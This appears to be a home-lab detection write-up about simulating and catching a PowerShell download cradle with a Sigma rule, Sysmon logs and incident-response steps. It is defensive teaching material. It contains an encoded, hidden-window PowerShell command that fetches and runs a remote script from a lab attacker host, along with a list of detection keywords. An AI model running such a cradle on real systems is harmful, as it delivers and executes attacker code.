# Scenario 02: Suspicious PowerShell

| | |
|---|---|
| **MITRE ATT&CK** | T1059.001 – Command and Scripting Interpreter: PowerShell |
| **Target** | Windows endpoint (10.10.10.10) |
| **Detection rule** | [suspicious-powershell.yml](../detections/sigma/suspicious-powershell.yml) |
| **Severity** | High |

## 1. Objective

Simulate a common malware-delivery pattern — a PowerShell "download cradle" that pulls and runs code from a remote host — and detect it via process-creation telemetry.

## 2. Attack simulation

On the Windows endpoint (simulating what a malicious document or payload would run), execute a hidden, encoded download command. Example of the *kind* of command this detects:

```powershell
powershell.exe -w hidden -enc <base64> 
# decodes to something like:
# IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.5/payload.ps1')
```

> In the lab, host a harmless test script on the Kali box so nothing dangerous actually runs.

## 3. Telemetry generated

**Sysmon Event ID 1 (Process Creation)** records the full command line, parent process, user, and hashes — the key data source here. Windows PowerShell script-block logging (Event ID 4104) adds the decoded content.

## 4. Detection

The [suspicious-powershell](../detections/sigma/suspicious-powershell.yml) rule matches PowerShell process creations whose command line contains obfuscation/download indicators (`-enc`, `IEX`, `DownloadString`, `-w hidden`, `FromBase64String`, …).

![Suspicious PowerShell alert](../assets/sc02-alert.png)

> _Replace with a screenshot of your SIEM alert._

## 5. Investigation

From the alert I examined:
- **Command line:** contained `-enc` + a hidden window → strong obfuscation signal.
- **Parent process:** e.g. `winword.exe` spawning PowerShell is highly suspicious (document → shell).
- **Network:** the decoded command reached out to 10.10.10.5 → confirmed the download cradle.
- **User context:** which account ran it, and whether it had admin rights.

## 6. Findings & response

A PowerShell download cradle executed on the Windows endpoint, reaching out to an attacker-controlled host. Real-world response:
- Isolate the host from the network.
- Capture the decoded script block and any downloaded artefact for analysis.
- Hunt for the same pattern across other endpoints.
- Identify and close the initial access vector (e.g. phishing attachment).

## 7. Lessons learned

- Encoded commands and hidden windows are rarely legitimate on a workstation — high-value detection.
- The **parent-child process relationship** (Office app → PowerShell) is often a stronger signal than the command line alone; worth a dedicated rule.
